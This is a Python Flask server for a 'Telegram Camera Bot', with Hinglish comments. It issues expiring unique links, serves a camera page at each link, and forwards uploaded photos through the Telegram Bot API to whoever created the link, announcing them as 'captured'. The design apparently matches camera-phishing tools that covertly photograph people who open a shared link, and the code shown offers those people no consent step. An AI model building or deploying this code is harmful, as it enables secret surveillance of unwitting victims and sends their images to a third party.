"""
Telegram Camera Bot - Web Application
=====================================
Flask web server jo camera page serve karta hai aur photos receive karta hai.

Setup:
1. .env file mein BOT_TOKEN aur WEBHOOK_URL daalo
2. pip install -r requirements.txt
3. gunicorn web_app:app (production)
   ya python web_app.py (development)
"""

import os
import uuid
import asyncio
import threading
from datetime import datetime, timedelta
from flask import Flask, render_template, request, jsonify, session
from telegram import Bot
from telegram.error import TelegramError

# ============ CONFIGURATION ============
BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")
WEBHOOK_URL = os.environ.get("WEBHOOK_URL", "https://your-app.onrender.com")
DATABASE = {}  # Simple in-memory database
LINK_EXPIRY_MINUTES = 10

# ============ FLASK APP ============
app = Flask(__name__)
app.secret_key = os.environ.get("SECRET_KEY", "your-secret-key-here")

# ============ DATABASE HELPERS ============

def cleanup_expired_links():
    """Purane links ko cleanup karta hai"""
    now = datetime.now()
    expired = []
    
    for unique_id, data in DATABASE.items():
        created_at = datetime.fromisoformat(data["created_at"])
        if now - created_at > timedelta(minutes=LINK_EXPIRY_MINUTES):
            expired.append(unique_id)
    
    for unique_id in expired:
        del DATABASE[unique_id]
    
    if expired:
        print(f"🧹 Cleaned up {len(expired)} expired links")

def generate_unique_id():
    """Unique ID generate karta hai"""
    return str(uuid.uuid4())[:8]

# ============ ROUTES ============

@app.route("/")
def home():
    """Home page"""
    active_links = len(DATABASE)
    server_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    
    html = """
    <!DOCTYPE html>
    <html>
    <head>
        <title>Telegram Camera Bot</title>
        <style>
            body { font-family: Arial, sans-serif; text-align: center; padding: 50px; }
            h1 { color: #0088cc; }
            .status { background: #f0f0f0; padding: 20px; border-radius: 10px; margin: 20px; }
        </style>
    </head>
    <body>
        <h1>🤖 Telegram Camera Bot</h1>
        <div class="status">
            <h2>✅ Bot is running!</h2>
            <p>Active links: """ + str(active_links) + """</p>
            <p>Server time: """ + server_time + """</p>
        </div>
    </body>
    </html>
    """
    return html

@app.route("/cam/<unique_id>")
def camera_page(unique_id):
    """Camera capture page render karta hai"""
    cleanup_expired_links()
    
    if unique_id not in DATABASE:
        return """
        <!DOCTYPE html>
        <html>
        <head>
            <title>Link Expired</title>
            <style>
                body { font-family: Arial, sans-serif; text-align: center; padding: 50px; }
                .error { color: #ff4444; font-size: 24px; }
            </style>
        </head>
        <body>
            <h1>❌ Link Expired or Invalid</h1>
            <p>This link has expired or doesn't exist.</p>
            <p>Please ask for a new link.</p>
        </body>
        </html>
        """, 404
    
    data = DATABASE[unique_id]
    data["status"] = "camera_opened"
    data["opened_at"] = datetime.now().isoformat()
    
    return render_template("camera.html", unique_id=unique_id, photo=data.get("photo"))

@app.route("/upload", methods=["POST"])
def upload_photos():
    """Photos receive karta hai aur Telegram pe bhejta hai"""
    try:
        cleanup_expired_links()
        
        data = request.json
        unique_id = data.get("unique_id")
        photos = data.get("photos", [])
        
        if not unique_id:
            return jsonify({"error": "Missing unique_id"}), 400
        
        if unique_id not in DATABASE:
            return jsonify({"error": "Invalid or expired link"}), 400
        
        if len(photos) == 0:
            return jsonify({"error": "No photos received"}), 400
        
        # Store photos in database
        DATABASE[unique_id]["photos"] = photos
        DATABASE[unique_id]["status"] = "photos_received"
        DATABASE[unique_id]["received_at"] = datetime.now().isoformat()
        
        # Send photos to original user via bot (async)
        thread = threading.Thread(
            target=send_photos_sync,
            args=(unique_id,),
            daemon=True
        )
        thread.start()
        
        return jsonify({
            "success": True, 
            "count": len(photos),
            "message": "Photos received and being sent"
        })
    
    except Exception as e:
        print(f"Upload error: {e}")
        return jsonify({"error": str(e)}), 500

@app.route("/status/<unique_id>")
def check_status(unique_id):
    """Link status check karta hai"""
    cleanup_expired_links()
    
    if unique_id not in DATABASE:
        return jsonify({"status": "expired"}), 404
    
    data = DATABASE[unique_id]
    return jsonify({
        "status": data["status"],
        "photos_count": len(data.get("photos", [])),
        "created_at": data["created_at"]
    })

# ============ TELEGRAM INTEGRATION ============

def send_photos_sync(unique_id):
    """Photos ko original user ko Telegram pe bhejta hai (synchronous)"""
    try:
        data = DATABASE.get(unique_id)
        if not data:
            print(f"No data found for {unique_id}")
            return
        
        user_id = data["user_id"]
        photos = data.get("photos", [])
        
        if not photos:
            print(f"No photos found for {unique_id}")
            return
        
        # Create bot instance
        bot = Bot(token=BOT_TOKEN)
        
        # Send message
        bot.send_message(
            chat_id=user_id,
            text=f"📸 *{len(photos)} photos captured!*\n\n"
                 f"👤 User: {data.get('user_name', 'Unknown')}\n"
                 f"⏰ Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
                 f"Captured photos:",
            parse_mode="Markdown"
        )
        
        # Send photos as media group (max 10 per group)
        media_group = []
        for i, photo in enumerate(photos):
            media_group.append({
                "type": "photo",
                "media": photo,
                "caption": f"Photo {i+1}/{len(photos)}" if i == 0 else None
            })
            
            # Send in batches of 10
            if len(media_group) == 10 or i == len(photos) - 1:
                try:
                    bot.send_media_group(
                        chat_id=user_id,
                        media=media_group
                    )
                    print(f"✅ Sent batch of {len(media_group)} photos")
                except TelegramError as e:
                    print(f"❌ Telegram error: {e}")
                except Exception as e:
                    print(f"❌ Error sending media group: {e}")
                media_group = []
        
        # Update status
        DATABASE[unique_id]["status"] = "completed"
        print(f"✅ All photos sent for {unique_id}")
        
    except Exception as e:
        print(f"❌ Error in send_photos_sync: {e}")

# ============ BOT INTEGRATION ============

def create_bot_link(user_id, user_name, photo_path):
    """Bot ke through unique link create karta hai"""
    unique_id = generate_unique_id()
    
    DATABASE[unique_id] = {
        "user_id": user_id,
        "user_name": user_name,
        "created_at": datetime.now().isoformat(),
        "status": "link_generated",
        "photos": [],
        "photo": photo_path
    }
    
    link = f"{WEBHOOK_URL}/cam/{unique_id}"
    return link, unique_id

# ============ API ENDPOINTS (for bot integration) ============

@app.route("/api/create-link", methods=["POST"])
def api_create_link():
    """API endpoint for bot to create links"""
    try:
        data = request.json
        user_id = data.get("user_id")
        user_name = data.get("user_name", "Unknown")
        photo_path = data.get("photo_path")
        
        if not user_id:
            return jsonify({"error": "Missing user_id"}), 400
        
        link, unique_id = create_bot_link(user_id, user_name, photo_path)
        
        return jsonify({
            "success": True,
            "link": link,
            "unique_id": unique_id,
            "expires_in": f"{LINK_EXPIRY_MINUTES} minutes"
        })
    
    except Exception as e:
        return jsonify({"error": str(e)}), 500

@app.route("/api/stats")
def api_stats():
    """Bot statistics"""
    cleanup_expired_links()
    
    return jsonify({
        "active_links": len(DATABASE),
        "total_photos": sum(len(d.get("photos", [])) for d in DATABASE.values()),
        "server_time": datetime.now().isoformat()
    })

# ============ BOT RUNNER (for web service) ============

def run_bot_in_thread():
    """Bot ko thread mein run karta hai"""
    from bot import run_bot
    thread = threading.Thread(target=run_bot, daemon=True)
    thread.start()
    print("🤖 Bot started in background thread")

# Bot ko immediately start karo (gunicorn ke liye)
run_bot_in_thread()

# ============ MAIN ============

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    print(f"🌐 Starting web server on port {port}...")
    print(f"🔗 Webhook URL: {WEBHOOK_URL}")
    app.run(host="0.0.0.0", port=port, debug=False)
